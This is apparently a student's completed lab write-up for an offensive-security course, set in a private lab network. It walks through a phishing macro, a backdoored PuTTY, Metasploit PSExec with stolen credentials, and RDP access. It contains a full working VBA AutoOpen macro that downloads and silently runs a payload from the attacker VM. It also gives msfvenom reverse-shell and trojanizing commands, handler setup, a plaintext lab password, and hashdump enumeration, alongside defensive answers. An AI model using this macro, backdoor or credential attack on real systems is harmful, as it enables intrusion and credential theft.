# Assignment: Initial Access and Execution Techniques \- Phishing, Backdooring, and Lateral Movement

## Learning Objectives

After completing this assignment, you will be able to:

1. Create and embed malicious macros into Microsoft Office documents to deliver payloads  
2. Backdoor legitimate Windows executables to maintain covert access  
3. Use stolen credentials with Metasploit's PSExec module to gain remote access  
4. Enumerate a compromised host using Meterpreter and identify valuable information for lateral movement  
5. Establish initial access via Remote Desktop Protocol (RDP) using compromised credentials  
6. Document each technique with screen recordings, command output, and explanations of attacker value

## Background

Initial access is a critical phase in the cyber kill chain. Threat actors use multiple techniques to gain a foothold inside a target network. This assignment covers four primary initial access and execution methods used in penetration testing and observed in real-world attacks:

- **Malicious Macros:** Microsoft Office macros (VBA) are commonly weaponized in phishing campaigns. A macro embedded in a Word document can download and execute arbitrary code when the document is opened and macros are enabled. This technique is widely used by threat groups such as APT28 (Fancy Bear), FIN7, Kimsuky, and APT32 (OceanLotus), as well as various financially motivated actors.  
    
- **Backdoored Executables:** Threat actors modify legitimate software to include hidden backdoors. When a user runs the backdoored program, the legitimate application functions normally while a covert payload executes in the background. Supply chain attacks and trojanized software distribution are common delivery mechanisms.  
    
- **Credential-Based Access (PSExec):** Stolen credentials can be leveraged with tools like Sysinternals PSExec to execute commands on remote systems. Metasploit provides a PSExec module that authenticates via SMB and deploys a Meterpreter session, mimicking lateral movement techniques used by threat actors who have harvested credentials from a compromised environment.  
    
- **Remote Desktop Protocol (RDP):** RDP provides graphical remote access to Windows systems. While RDP is more commonly documented as a lateral movement technique (T1021.001), threat actors also use it for initial access when they obtain valid credentials through phishing or credential dumps. Groups such as Scattered Spider, LAPSUS$, and Wizard Spider have leveraged compromised credentials for RDP-based access. RDP sessions blend with legitimate remote administration activity, making detection difficult.

**MITRE ATT\&CK Reference:**

* [T1566 \- Phishing](https://attack.mitre.org/techniques/T1566/)  
* [T1204 \- User Execution](https://attack.mitre.org/techniques/T1204/)  
* [T1195.002 \- Supply Chain Compromise: Compromise Software Supply Chain](https://attack.mitre.org/techniques/T1195/002/)  
* [T1021.001 \- Remote Services: Remote Desktop Protocol](https://attack.mitre.org/techniques/T1021/001/)  
* [T1133 \- External Remote Services](https://attack.mitre.org/techniques/T1133/)  
* [T1078 \- Valid Accounts](https://attack.mitre.org/techniques/T1078/)  
* [T1059.005 \- Command and Scripting Interpreter: Visual Basic](https://attack.mitre.org/techniques/T1059/005/)  
* [T1059.001 \- Command and Scripting Interpreter: PowerShell](https://attack.mitre.org/techniques/T1059/001/)  
* [T1055 \- Process Injection](https://attack.mitre.org/techniques/T1055/)  
* [T1036 \- Masquerading](https://attack.mitre.org/techniques/T1036/)

---

## Lab Environment Setup

Use your Windows 10 VM on Proxmox. You need standard user (champuser) and administrator access.

**Pre-requisites:**

1. Install Microsoft Word on your Windows 10 host using the provided installer as champuser:  
     
   [https\://tinyurl.com/2wfxfyb5](https://tinyurl.com/2wfxfyb5)

* Screenshots:
<img width="544.5" height="410" alt="image" src="https://github.com/user-attachments/assets/e8cca340-e928-4c20-8df0-2375f5d4e0ac" />

* <img width="545.5" height="350.5" alt="image" src="https://github.com/user-attachments/assets/c9a1c410-5cb5-4d06-bea2-1378a1529d55" />
 

2. Extract the file and double-click on the ‘install’ script. 
 
* <img width="646" height="477" alt="image" src="https://github.com/user-attachments/assets/d8383d6f-900b-43ca-a5a6-0f7204d4fd88" />

3. Wait for the install to finish. When it completes, it will have installed Microsoft Word.  

* <img width="674" height="354.5" alt="image" src="https://github.com/user-attachments/assets/7a6e2880-82a1-457e-b36c-5c5d78c3dd54" />

* <img width="538.5" height="344" alt="image" src="https://github.com/user-attachments/assets/a993de26-15aa-47d4-85db-b716086a12a8" />

* <img width="709" height="529" alt="image" src="https://github.com/user-attachments/assets/d99a45ae-6e87-4ab8-aabd-f7505a0fd4a5" />

4. Ensure Metasploit Framework is installed on your Kali/attack VM
* Confirm Metasploit is installed in a fresh terminal
* Command:
```
msfconsole -v
```
* Output Screenshot:
<img width="449" height="191" alt="image" src="https://github.com/user-attachments/assets/cb8d3cc9-7ec2-480a-8acd-61d054da8e18" />

5. Have network connectivity between your attack VM and the Windows 10 target
* I could ping my Kali VM from Windows but not the other way around.
* So I have to edit my Windows Firewall Rules via Admin PowerShell
* Command:
```
New-NetFirewallRule -DisplayName "Allow Kali IP Through" -Protocol ICMPv4 -IcmpType 8 -Direction Inbound -Action Allow -RemoteAddress 10.0.17.25
``` 

* Output Screenshots:
<img width="599.5" height="446" alt="image" src="https://github.com/user-attachments/assets/c019bac1-adc0-438e-88b9-3b84d7780114" />

<img width="609" height="395" alt="image" src="https://github.com/user-attachments/assets/f1d0096d-e918-465a-80b5-6d3bc18ea768" />



6. Perform all tasks as **champuser** unless otherwise specified

***

***

# Tasks

## **Task 1: Macro Creation and Delivery (25 points)**

#### **Objective:** Create a malicious macro in Microsoft Word that downloads and executes a payload, demonstrating the technique threat actors use in phishing campaigns.

| ⚠️ **NOTE** ⚠️|
| :--- |
| **This task demonstrates how macro-based phishing attacks work. The macro you create will download one of the exes from your Metasploit handler and execute it. This is the same technique used by advanced persistent threat groups in targeted attacks.** |

### **Steps:**

1. Open Word and navigate to **View \> Macros \> View Macros**  
2. Enter **"AutoOpen"** as the Macro Name and click **Create**

<img width="1121" height="850" alt="image" src="https://github.com/user-attachments/assets/dd98b078-4a9c-436d-89a6-443a05d6cb04" />

* Screenshot:
<img width="617" height="496" alt="image" src="https://github.com/user-attachments/assets/0b23e3a3-f955-4575-b6e2-a14c5a6311db" />



3. In the VBA editor, delete the default content and paste the provided macro code

<img width="1124" height="827" alt="image" src="https://github.com/user-attachments/assets/8808951e-96d2-4594-994b-3a9db54dc174" />


```vb
Sub AutoOpen()
    Dim objShell As Object
    Dim objHTTP As Object
    Dim objStream As Object
    Dim strPath As String
    Dim strURL As String

    ' --- CONFIGURATION ---
    ' REPLACE THIS WITH YOUR ACTUAL IP ADDRESS AND RAT NAME
    strURL = "http://10.0.17.25:80/RAT.exe"
    strPath = Environ("USERPROFILE") & "\Documents\launcher.exe"
    ' ---------------------

    ' 1. Validate URL
    If InStr(strURL, "YOUR_ACTUAL_IP") > 0 Then
        MsgBox "ERROR: You must replace YOUR_ACTUAL_IP with your real IP address.", vbCritical
        Exit Sub
    End If

    On Error GoTo ErrHandler

    ' 2. Download File
    Set objHTTP = CreateObject("MSXML2.XMLHTTP")
    objHTTP.Open "GET", strURL, False
    objHTTP.Send

    If objHTTP.Status <> 200 Then
        MsgBox "Download Failed. HTTP Status: " & objHTTP.Status, vbCritical
        Exit Sub
    End If

    ' 3. Save File
    Set objStream = CreateObject("ADODB.Stream")
    objStream.Type = 1 ' adTypeBinary
    objStream.Open
    objStream.Write objHTTP.ResponseBody
    objStream.Position = 0
    objStream.SaveToFile strPath, 2 ' adSaveCreateOverWrite
    objStream.Close

    ' 4. Verify File Exists
    If Dir(strPath) = "" Then
        MsgBox "CRITICAL: File was not saved to disk.", vbCritical
        Exit Sub
    End If

    ' 5. Run File
    Set objShell = CreateObject("WScript.Shell")
    objShell.Run "cmd /c """ & strPath & """", 0, False

    Exit Sub

ErrHandler:
    MsgBox "ERROR " & Err.Number & ": " & Err.Description, vbCritical
End Sub
```

4. Replace the placeholder IP address (`YOUR\_ACTUAL\_IP`) with the IP address of your attack VM: `10.0.17.25`  
5. Set up your Metasploit listener to receive the connection
#### Ensure Real-Time Protection is off in Windows Defender 
#### Two ports, two jobs:
* Port 80 = the download port. The macro hardcodes http://10.0.17.25:80/RAT.exe, so my web server must listen on 80 and serve a file literally named `RAT.exe`.
* LPORT (e.g. 5555) = the callback port. This is where the running payload connects back to your handler. It has nothing to do with port 80. The 5555 is fine here.
#### Generate the payload named `RAT.exe` to match the macro’s URL:
```
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.17.25 LPORT=5555 -f exe -o RAT.exe
```

#### Host it on port 80 from the directory containing `RAT.exe`:
```
python3 -m http.server 80
```

#### Start the handler in a new terminal:
```
msfconsole -q
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 10.0.17.25
set LPORT 5555
exploit
```

* Output Screenshot:
<img width="714" height="288" alt="image" src="https://github.com/user-attachments/assets/1d3816a3-16c6-4667-99fc-567d87823e9b" />

* Output Screenshot:
<img width="697" height="429" alt="image" src="https://github.com/user-attachments/assets/525de473-bac6-415a-abbd-6f2f107e9ae7" />


6. Click the **Play button** in the VBA editor to execute the macro  
7. Verify that a shell session is established in Metasploit
* Screenshot: 
<img width="707" height="567" alt="image" src="https://github.com/user-attachments/assets/85cc4182-f84c-4f6d-94fe-a88491409775" />

8. Kill the Metasploit session and restart the listener for subsequent tasks

| ⚠️ Important ⚠️ |
| :---- |
| The macro code includes error checking and placeholder validation for lab safety. In a real attack, these safety checks would not be present. The macro downloads a **.exe** file via HTTP, saves it to the user's Documents folder, and executes it using **Shell**. |

| ⚠️ Tech Journal Submission ⚠️ |
| :---- |
| Submit the following:  
1. a video showing the VBA editor with your macro code being pasted.
* Video: [Video 1](https://www.icloud.com/photos/#/icloudlinks/026K1VFiE2McJ9SLJCvs5KYEQ/)  
2. a video of the macro executing and the download occurring.
* Video: [Video 2](https://www.icloud.com/photos/#/icloudlinks/0dfDJ9vVqSRahMMP4VCmlylMg/)  
3. a video of the Meterpreter session being established in Metasploit
* Video: [Video 3](https://share.icloud.com/photos/030OBcqtj_dx5IQrFOwAtCdEg)  
4. an explanation of how this macro achieves code execution:

#### Complex: The macro is written in VBA and named AutoOpen, which Word treats as an automatic entry point: it runs on its own the moment the document opens and macros are allowed, with no further clicks from the victim. Once it fires, it creates an MSXML2.XMLHTTP object and makes an HTTP GET to the attacker's URL, pulls back the raw bytes of the executable, and uses an ADODB.Stream object to write those bytes to disk at Documents\launcher.exe. It then creates a WScript.Shell object and calls .Run with cmd /c to launch that file, using a hidden window and a non-blocking call so nothing visibly pops up for the user. So the chain is: document opens, macro auto-triggers, remote binary is downloaded, written to disk, and executed silently. The "execution" the victim performs is simply opening a Word file; the macro is what bridges that harmless-looking action to running an arbitrary program.

#### Simple: The macro is written in VBA and named AutoOpen, which means it runs automatically when the Word document is opened and macros are enabled. It downloads an executable file from the attacker's URL and saves it as launcher.exe in the user's Documents folder. It then uses WScript.Shell to run the file in the background without showing a window to the user. In simple terms, the process is: the user opens a Word document, the macro runs automatically, downloads a file, saves it to the computer, and launches it silently. The user only needs to open the document, while the macro handles the rest without making it obvious that a program is running.

5. the MITRE ATT&CK technique ID.
#### The execution itself maps to T1059.005 (Command and Scripting Interpreter: Visual Basic), because it's VBA (Visual Basic for Applications) doing the work. That pairs with T1204.002 (User Execution: Malicious File) for the victim opening the document, and the delivery sits under T1566.001 (Phishing: Spearphishing Attachment).

***

**Questions to Answer:**  
1. Why is the "AutoOpen" macro name significant? 
#### `AutoOpen` is a reserved name in Microsoft Word. Word automatically runs a procedure called `AutoOpen` as soon as the document is opened, so the attacker does not need the victim to find a button, run anything manually, or take any action beyond opening the file and allowing macros. That automatic-on-open behavior is exactly what makes it useful in phishing: the entire payload chain kicks off from the one thing a victim is socially engineered to do, which is open the attachment.
2. What defensive measures can organizations implement to block macro-based attacks?
* Block macros in Office files that came from the internet using the Group Policy setting "Block macros from running in Office files from the Internet," which keys off Mark of the Web. This stops the most common delivery path outright.
* Disable macros by default and only allow digitally signed macros from trusted publishers.
* Ensure Microsoft Defender Attack Surface Reduction rules are ON, especially "Block Win32 API calls from Office macros" and "Block Office applications from creating child processes," which would stop this macro from spawning cmd.
* Filter email so macro-enabled attachments are stripped, flagged, or detonated in a sandbox before delivery.
* Use application allowlisting (AppLocker or WDAC) so an unknown launcher.exe cannot run even if it lands on disk. 


***


## **Task 2: Backdoor an Executable (25 points)**

#### **Objective:** Add a backdoor to a legitimate Windows program that you’d use on a day-to-day basis, demonstrating how supply chain attacks and trojanized software can be used to maintain covert access.

|⚠️ NOTE ⚠️|
| :---- |
| Backdooring an executable involves embedding a malicious payload into a legitimate program. When the user runs the program, the original functionality works normally while the backdoor executes silently in the background. This technique is commonly observed in supply chain compromises. |

### **Steps:**

1. Download several legitimate Windows executables you would use regularly (e.g., PuTTY, WinSCP, or apps from PortableApps.com)  
2. Locate a resource on backdooring EXE files with msfvenom to understand the technique:
* Resource 1: [Metasploit Unleashed: Backdooring EXE Files (OffSec)](https://www.offsec.com/metasploit-unleashed/backdooring-exe-files/)
* Resource 2: [How to use msfvenom (Rapid7 / Metasploit Framework docs)](https://rapid7.github.io/metasploit-framework/docs/using-metasploit/basics/how-to-use-msfvenom.html)
* Resource 3: [Metasploit Unleashed: msfvenom (OffSec)](https://www.offsec.com/metasploit-unleashed/msfvenom/)
3. Use msfvenom to embed a Meterpreter payload into the executable:
* Change directories to `/var/www` and download the legitimate executable, in this case, the popular PuTTY client:
* Command via [Resource 1](https://www.offsec.com/metasploit-unleashed/backdooring-exe-files/):
```
wget http://the.earth.li/~sgtatham/putty/latest/x86/putty.exe
```
* Output Screenshot: <img width="842" height="272" alt="image" src="https://github.com/user-attachments/assets/9f568777-7c6f-4b9c-80cd-dc89a2791ea1" />

### ERROR: Had a "Temporary failure in name resolution."
* That error is a DNS / networking problem.
* Troubleshooting commands:
```
ping -c3 8.8.8.8        
```
* The command above **tests raw internet connectivity (no DNS)**
```
ping -c3 google.com     
```
* The command above **tests DNS on top of that**
* Output Screenshot:
<img width="816" height="689" alt="image" src="https://github.com/user-attachments/assets/7877300d-8436-458b-9511-db72115cc742" />

#### Those commands show: 

* `ping 10.0.17.50` → works → the lab network to my Windows VM is fine.
* **`ping -c3 google.com` → FAILS with “name resolution” → DNS is broken.**
* `ping -c3 8.8.8.8` → works → I do have a route to the internet.

#### To fix this I have to point Kali to a different server:
* First I'm going to check what's there now:
```
cat /etc/resolv.conf
```
* Since I'd rather not lose internal resolution even briefly, I'm going to **append** instead of replace so both servers are available
* Command:
```
echo -e "search cyber.local\nnameserver 10.0.17.2\nnameserver 8.8.8.8" | sudo tee /etc/resolv.conf
```

* Output Screenshot:
<img width="847" height="347" alt="image" src="https://github.com/user-attachments/assets/3e61bc63-aada-4109-ab76-67f987dd30e8" />

***


#### Retry `wget` command (using `sudo` this time to avoid `Permission Denial`):
* Output Screenshot:
<img width="869" height="773" alt="image" src="https://github.com/user-attachments/assets/1fbbea38-51bf-442b-a2a4-67b5ab46d7bb" />

***

### Back on track:
* Next, we use `msfvenom` to inject a `meterpreter` reverse payload into our executable, encode it 3 times using `shikata_ga_nai` and save the backdoored file into our webroot directory:
```
sudo msfvenom -a x86 --platform windows -x putty.exe -k -p windows/meterpreter/reverse_tcp lhost=10.0.17.25 lport=5555 -e x86/shikata_ga_nai -i 3 -b "\x00" -f exe -o puttyX.exe
```

* Output Screenshot:
<img width="1509" height="902" alt="image" src="https://github.com/user-attachments/assets/60ae22eb-c5b4-4981-8459-545097a04cf5" />

***


4. Set up your Metasploit listener to receive the connection.

| The Practical Flow is: |
| :---- |
| 1. Listener running in its own tab (handler waiting) 
| 2. HTTP server running in its own tab (serving /var/www)
| 3. Then over on [Windows 10 VM], download `puttyX.exe` and run it 

* Since we have selected a `reverse meterpreter` payload, we need to setup the exploit handler to handle the connection back to our attacking (Kali) machine:
```
msfconsole -q
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 10.0.17.25
set LPORT 5555
exploit
```

* Output Screenshot:
<img width="731" height="380" alt="image" src="https://github.com/user-attachments/assets/f1b0c2bb-ceb0-473a-a576-1e139a6ab50d" />

***



* Get HTTP Server to run in a fresh terminal via the `/var/www` path:
```
python3 -m http.server 8000
```

* Output Screenshot:
<img width="756" height="597" alt="image" src="https://github.com/user-attachments/assets/d15c7c27-b73c-40a7-be54-7e267f3b93cf" />

***


* In Windows VM browser type:
```
http://10.0.17.25:8000/puttyX.exe
```

* Output Screenshot if the server wasn't started via `/var/www`:
<img width="1036" height="451" alt="image" src="https://github.com/user-attachments/assets/f90934fc-4475-4845-8937-b571234178b5" />

***

5. Execute the backdoored program on your Windows 10 VM  

### Correct Output:
<img width="954" height="223" alt="image" src="https://github.com/user-attachments/assets/16d58956-0679-4ebc-bd49-35dc55c92689" />

***

* On Windows Download and Start the **_special_** version of `Putty`:
<img width="570" height="422" alt="image" src="https://github.com/user-attachments/assets/255d3030-eee2-4da1-abd8-832c3ade0b30" />

<img width="552" height="536" alt="image" src="https://github.com/user-attachments/assets/0a0b231f-4305-4e84-b929-4e3ff82ecbb9" />

***




6. Verify that a Meterpreter session is established:
* Back on Kali, ensure the session is opened:
<img width="765" height="459" alt="image" src="https://github.com/user-attachments/assets/b23540c2-8079-4ee6-abb2-e683eeb42e96" /> 

***

7. Verify that the original program still functions normally for the end user:
#### In the `Backdoored` Putty, the easiest SSH target is my Kali VM itself:
* In a fresh Kali terminal ensure `ssh` is running:
```
sudo systemctl start ssh
```

```
sudo systemctl status ssh
```

```
sudo systemctl enable --now ssh
```

* Output Screenshot:
<img width="927" height="632" alt="image" src="https://github.com/user-attachments/assets/f6317731-95f6-4f17-aa6b-fd9c227ce842" />

***


* In the Backdoored Putty Session:
<img width="553" height="536" alt="image" src="https://github.com/user-attachments/assets/1202368b-45a7-4b40-9d4c-0f649b89795c" />

***

* Output Screenshot:
<img width="813" height="376" alt="image" src="https://github.com/user-attachments/assets/2c7d3387-f680-4215-bdeb-cebafe326aa5" />


8. Kill the session and restart the listener for subsequent tasks


| ⚠️ Important ⚠️ |
| :---- |
| Ensure you test that the backdoored application still works as expected. This demonstrates the risk that users could be unaware that executing a normal-looking application has granted an attacker remote access to their system. |

| ⚠️ Tech Journal Submission ⚠️ |
| :---- |
| 1. Submit a video showing: 
| - The Metasploit commands used to embed the payload:  
| - The Meterpreter session being established when executing the backdoored program:
| - The original program still functions correctly (for example, if you backdoor putty, then show that it can still connect to an SSH server):

* YouTube Link: [Task 2 Complete Video](https://youtu.be/5vjYq7eFd9U?si=2WLXqth5A3Fc2dqy)

| |
| :---- |
| 2. An explanation of how this technique achieves persistence and evasion:
* This technique hides a `Meterpreter` payload inside a real program the user already wants, in my case `PuTTY`, so it slips past both the person and their security tools. Because `msfvenom` was run with the option that keeps the original program working, PuTTY still opens and connects to `SSH` exactly like normal, so the user has no reason to think anything is wrong and happily keeps the file. That trust is the main form of **evasion**: the malware gets to run under the name of software the user chose to install. The payload was also encoded a few times to scramble its pattern and try to fool signature-based antivirus, though in practice that is weak now, since Windows Defender still caught and deleted my file until I turned it off. As for **persistence**, this method does not truly survive a reboot on its own. What it does is reinfect through habit: every time the user opens their _trusted_ PuTTY, my `backdoor` runs again and my session comes back.

| |
| :---- |
| 3. The MITRE ATT&CK technique ID:  
#### The main one for this task is T1195.002 (Supply Chain Compromise: Compromise Software Supply Chain)

***

**Questions to Answer:**  
1. Why is it difficult for antivirus software to detect backdoored executables?
#### It is hard because the malicious code is buried inside a real, trusted program, so most of the file is still genuine software and nothing obvious stands out. On top of that, tools like msfvenom can scramble the payload with encoding and do it in many different ways, so the same backdoor can be rebuilt over and over to look like a brand new file each time.  _That said, it is not foolproof. Newer antivirus and EDR tools watch how a program behaves once it runs, not just what it looks like, which is why Windows Defender still caught my file until Real-Time Protections were off._
2. How could an attacker distribute a backdoored executable at scale? 
#### The easy way is to disguise it as something lots of people already want and push it through channels they already use. That means things like fake or copycat download sites, pirated or cracked software, trojanized installers posted on sketchy third-party download portals, email attachments in phishing attacks, or fake software updates.  A more `advanced` version is attacking the real software maker and slipping the backdoor into their official product or update, so it reaches everyone who trusts that vendor. In every case the trick is the same: hide the backdoor inside something that looks desirable and legitimate so people install it themselves.
3. What is the risk of using unsigned or unverified software from third-party sources? 
#### The risk is that you have no real way to know the file is genuine or that it has not been tampered with. A digital signature is the check that proves the software really came from the company that claims to have made it and that nobody altered it afterward. When software is unsigned or comes from a random third-party source, you are basically trusting a stranger, and running it could hand an attacker full access to your system without you ever noticing. The safer habit is to download only from the official vendor and verify the signature or file hash before running it.

***


## **Task 3: Credential-Based Lateral Movement with PSExec (25 points)**

#### **Objective:** Use stolen credentials with Metasploit's PSExec module to gain remote access to the target system and enumerate it using Meterpreter.

| ⚠️ NOTE ⚠️ |
| :---- |
| PSExec is a legitimate Sysinternals tool for remote command execution. Metasploit's PSExec module leverages SMB authentication to deploy a Meterpreter session, mimicking lateral movement techniques used by threat actors who have harvested credentials. |

**Lab Setup:**

As **administrator**: these two prep steps just remove Windows protections that would otherwise block the lab. They aren’t part of the “attack". 

1. Ensure you have valid champuser credentials for the Windows 10 VM  
2. Configure the Windows 10 VM to allow PSExec by adding the required registry key:

```
REG ADD HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\system /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
```
* Output Screenshot:
<img width="1057" height="140" alt="image" src="https://github.com/user-attachments/assets/c68a654f-d4db-45d7-bcb3-86348bfa3518" />

#### Why: 
#### By default Windows strips administrative rights from local accounts when they log in remotely. `PSExec` needs full admin rights over the network to install its service, so this key turns that filtering off. Without it, my credentials authenticate but the module fails to get the access it needs.


3. Disable the Windows Firewall on the target VM for this lab exercise via these commands:
```
netsh advfirewall set allprofiles state off
```

* Verify it’s actually off:
```
netsh advfirewall show allprofiles | findstr State
```

### ⚠️ Turn it back on when the lab is done ⚠️:
```
netsh advfirewall set allprofiles state on
```

* Output Screenshot:
<img width="1055" height="325" alt="image" src="https://github.com/user-attachments/assets/3e89385c-0645-4d1d-8c3d-f9a624074ed5" />




### **Steps:**

4. Search for and configure the PSExec module in Metasploit
* On my Kali attack VM, launch `msfconsole`:
```
msfconsole -q
search psexec
```
* Output Screenshot:
<img width="816" height="894" alt="image" src="https://github.com/user-attachments/assets/45d1fbb6-8213-4ec6-9ab6-2df36bc2689b" />


5. Set all required options (RHOST, SMBUSER, SMBPASS) and verify with show options
```
use exploit/windows/smb/psexec
set RHOSTS 10.0.17.50
set SMBUSER champuser
set SMBPASS Ch@mpl@1n!25
```
6. Use a Meterpreter payload: `windows/x64/meterpreter/reverse_https`:
```
set PAYLOAD windows/x64/meterpreter/reverse_https
```

7. Use a non-default port (not 4444) to avoid triggering common alerts 
```
set LHOST 10.0.17.25
set LPORT 3333
``` 
8. Execute the module and verify the Meterpreter session is established
```
show options
exploit
```

* Output Screenshot All put together:
<img width="847" height="408" alt="image" src="https://github.com/user-attachments/assets/beb6c913-7088-47a5-b98a-3187d7d97d34" />


9. Run `getuid` to confirm your user security context:
* Output Screenshot:
<img width="1540" height="317" alt="image" src="https://github.com/user-attachments/assets/03bb9167-37bf-482f-8575-b815a183db2d" />


10. Execute the following enumeration commands in Meterpreter and document each:
* ipconfig  
* sysinfo  
* ps  
* netstat -an  

    * **5 additional enumeration commands of my choice**

    - arp
    - route
    - getprivs
    - hashdump
    - shell



| ⚠️ Important ⚠️ |
| :---- |
| Using **reverse_https** instead of **reverse_tcp** is significant because HTTPS traffic blends with normal web browsing and is less likely to be flagged by network monitoring tools. The non-default port selection demonstrates operational awareness, as port 4444 is a well-known indicator of Metasploit activity. 

| ⚠️ Tech Journal Submission ⚠️ |
| :---- |
| Submit the following for each of the 9 commands:  
| 1. Video of the exact command I ran and my enumeration executions: 
* YouTube Link: [Video of 9 Enumeration Commands](https://youtu.be/33q-HfmD1sA?si=8l8OPWgi-TQhH3tS)

| |
| :---- |
| 2. an explanation paragraph describing what the output reveals to an attacker:

#### ipconfig — The ipconfig output shows the compromised host’s IP address(es), subnet mask, default gateway, and DNS servers. To an attacker this draws the first map of where they’ve landed: the subnet mask reveals how large the local network is and therefore how many other machines might be reachable, while the gateway and DNS entries point toward the routers and internal infrastructure worth pivoting to next.

#### sysinfo — The sysinfo output reveals the hostname, OS name and build number, architecture, logged-on user count, and domain or workgroup membership. To an attacker this fingerprints the target: the exact OS build dictates which privilege-escalation exploits will work, and the domain membership shows whether this is an isolated workstation or a machine joined to a larger Active Directory environment worth expanding into.

#### ps — The ps output lists every running process with its PID, owning user account, and session, mapping everything executing on the box. To an attacker this exposes which security products (EDR) are running to avoid, which processes belong to privileged users for token theft, and which trusted processes like explorer.exe make good hosts to migrate into for a stealthier, more durable foothold.

#### netstat -an — The netstat -an output lists all active connections and listening ports in numeric form, with local and remote addresses and their state. To an attacker this reveals the host’s trust relationships: established connections show which servers this machine already talks to (file servers, domain controllers, databases), exposing the quiet, already-trusted paths that are ideal routes for lateral movement.

#### arp — The arp output displays the ARP cache, listing the IP and MAC addresses of other machines this host has recently communicated with on the local network. To an attacker this is a ready-made list of live neighboring systems to target next, effectively naming nearby hosts for lateral movement without having to run a noisy network scan that might trip detection.

#### route — The route output (route table) shows the networks the host knows how to reach and the gateways it uses to get there. To an attacker this reveals which additional subnets and segments are routable from this machine, highlighting pathways into other parts of the network. Including segments that might otherwise seem isolated, which can be used for planning the next pivot.

#### getprivs — The getprivs output lists the Windows privileges currently assigned to the session’s token, such as SeDebugPrivilege or SeImpersonatePrivilege. To an attacker these privileges are the keys to escalation: holding rights like impersonation or debug allows techniques such as stealing other users’ tokens, injecting into protected processes, or elevating toward SYSTEM-level control.

#### hashdump — The hashdump output extracts the local account password hashes from the SAM database on the compromised host. To an attacker this is prime lateral-movement fuel: those hashes can be cracked offline to recover plaintext passwords, or passed directly to other systems in a pass-the-hash attack to authenticate as those users without ever knowing their actual password.

#### shell — The shell command drops the attacker from Meterpreter into a native Windows command prompt (`cmd.exe`) running in the session’s security context. To an attacker this provides a familiar, flexible environment to run **any** built-in Windows command or script directly on the target, enabling deeper enumeration and actions that blend in as ordinary command-line activity on the host.
| |
| :---- |
| 3. the MITRE ATT&CK technique ID: 

#### The main one for this task is: MITRE ATT&CK technique ID: T1057 (Process Discovery) and it's used with T1055 (Process Injection) 

| |
| :---- |
| 4. a video of the PSExec module execution establishing the session:
* YouTube Link: [Video of PSExec Module Execution](https://youtube.com/shorts/sDbqjbk8dPg?si=iTu8ylGj6rOxqy3y)

| |
| :---- |
| 5. and a video of the screenshare module showing the Windows 10 desktop:
* YouTube Link: [Video of Screenshare Command](https://youtu.be/Bko3fNunZ3Y?si=07NXKnGBa0lmJe_X)


***


**Questions to Answer:**  
1. Why would you use `reverse_https` instead of `reverse_tcp`?  
* ​`reverse_https` wraps the callback traffic between the compromised host (Windows VM) and the attacker (Kali VM) in TLS encryption over port 443 (which is the same protocol and port as ordinary web browsing).  This is important for two reasons: **First**, the payload traffic is encrypted, so network defenders using deep packet inspection or IDS/IPS signatures can’t read the contents of the Meterpreter communication the way they could with plaintext `reverse_tcp`. **Second**, it blends in because a Windows machine constantly making outbound HTTPS connections is completely normal, so the beacon doesn’t stand out against baseline traffic.
2. Why is using a non-default port important for operational security?
* `Port 4444` is the well-known default for `Metasploit/Meterpreter`, so SIEM rules, and antivirus/EDR products specifically watch for connections on it.  Observing traffic to 4444 is almost a signature of Metasploit activity by itself. Choosing a non-default port removes that high-confidence indicator and forces defenders to detect the activity on its behavior, rather than on a known-bad port number.
3. Which of the 9 enumeration commands revealed the most valuable information for lateral movement and why?  
* The `ps` command revealed the most valuable information personally. It listed every running process on the target (Windows VM) along with each process’s `PID`, the user account it was running under, and its session/architecture. This was helpful for me because it allowed me to locate `explorer.exe` and its PID, which was running in the interactive desktop session as `champuser`. I needed that PID to `migrate` my Meterpreter session out of the non-interactive service session (Session 0, where PSExec dropped me as SYSTEM) and into champuser’s interactive desktop. Only after migrating into explorer.exe was I able to successfully run `screenshare` and view the screen of my Windows VM.
4. How does the **getuid** output confirm the stolen credential attack was successful? 
* ​`getuid` reports the Windows account that the `Meterpreter` session is currently executing as. In other words, `getuid` states I’m executing as a legitimate account only because I **reused its credentials**. Which is the entire point of a valid-accounts / credential-based attack.

***


## **Task 4: RDP as Initial Access (25 points)**

#### **Objective:** Enable Remote Desktop Protocol on the target system and establish a graphical remote session using compromised credentials, demonstrating how attackers use RDP for hands-on-keyboard access and lateral movement.

|⚠️ NOTE ⚠️|
| :---- |
| RDP is one of the most commonly abused remote access protocols. While primarily documented as a lateral movement technique (T1021.001), threat actors also leverage stolen credentials for RDP-based initial access. Groups such as Scattered Spider and LAPSUS$ have used compromised credentials to authenticate via RDP for interactive, graphical access. Unlike command-line tools, RDP sessions appear similar to legitimate remote administration activity. |

### Prep on Windows VM:
1. Enable Remote Desktop on your Windows 10 VM through System Properties or Group Policy 
*  Settings → System → Remote Desktop → toggle **On**
Output Screenshots:
<img width="1044" height="778" alt="image" src="https://github.com/user-attachments/assets/fb4b50c1-b4d0-4bac-9d7b-7f4389e5ebba" />
<img width="984" height="775" alt="image" src="https://github.com/user-attachments/assets/4ff6150a-4820-4d04-b336-cb928cc50c06" />


2. Verify RDP is listening on port 3389 using the command below on Windows 10:
* In commands prompt type:
```
netstat -an | findstr 3389
```
* Output Screenshot:
<img width="719" height="281" alt="image" src="https://github.com/user-attachments/assets/e5871b50-613d-4ab0-aba9-c8599f09e5ea" />

### **Steps:**

1. From your attack VM, use `xfreerdp3` or equivalent RDP client to connect to the Windows 10 VM:
* Command:
```
xfreerdp3 /v:10.0.17.50 /u:champuser '/p:Ch@mpl@1n!25'
```

* Initially, the command above didn't work due to the `!` in the password.  In an interactive bash shell, `!` triggers history expansion  `!25` meaning, **“paste in history command number 25.”** Command #25 in my history happened to be rm 01_user_groups_privs.txt.
* To fix this I added quotes around the password.
* Output Screenshot:
<img width="1500" height="899" alt="image" src="https://github.com/user-attachments/assets/a1612899-f2bf-4dc2-b42c-c3e510a53834" />

2. Authenticate using the `champuser` credentials
#### When prompted: Type `Y` to trust the certificate.
3. Verify successful connection by viewing the Windows desktop remotely  
4. Record the entire RDP session from connection to logout of the RDP session

|⚠️ Tech Journal Submission ⚠️|
| :---- |
| Submit the following:  
| 1. a video of the RDP client connection command from the attack VM through to the desktop appearing with a brief exploration of the remote desktop to prove interactive access:
